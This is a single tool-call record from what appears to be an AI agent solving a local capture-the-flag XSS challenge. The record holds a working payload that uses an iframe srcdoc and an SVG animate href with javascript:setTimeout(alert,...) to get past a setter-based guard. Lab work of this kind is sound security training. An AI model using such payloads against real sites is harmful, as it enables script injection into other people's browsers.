# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试setTimeout间接调用alert绕过setter保护

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify setTimeout(alert,XSS) bypasses Object.defineProperty setter in iframe srcdoc","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"solution=\u003ciframe srcdoc=\u0026lt;svg\u0026gt;\u0026lt;animate attributeName=href values=javascript:setTimeout(alert,0,XSS) /\u0026gt;\u0026lt;a id=x\u0026gt;click\u0026lt;/a\u0026gt;\u0026lt;/svg\u0026gt;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试setTimeout间接调用alert绕过setter保护","identifier":"xss_iframe_srcdoc_settimeout_bypass","next_movements":[{"id":"try_non_setter_js_call","op":"doing"}]}
```

